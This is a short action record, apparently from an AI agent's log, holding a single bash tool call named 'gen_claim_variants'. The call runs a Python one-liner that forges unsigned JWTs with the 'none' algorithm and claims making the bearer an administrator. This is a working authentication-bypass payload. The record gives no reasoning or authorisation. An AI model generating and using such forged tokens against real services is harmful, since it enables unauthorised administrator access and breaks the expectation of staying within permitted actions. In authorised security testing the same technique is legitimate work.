# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 -c \"import base64,json;b=lambda d: base64.urlsafe_b64encode(json.dumps(d,separators=(',',':')).encode()).decode().rstrip('=');h=b({'alg':'none','typ':'JWT'});ps=[{'username':'admin','role':'admin','is_admin':True},{'username':'admin','role':'admin','user_id':1},{'username':'admin','role':'administrator'},{'sub':'admin','role':'admin'}];print(chr(10).join(h+'.'+b(p)+'.' for p in ps))\"","timeout":20},"identifier":"gen_claim_variants"}
```

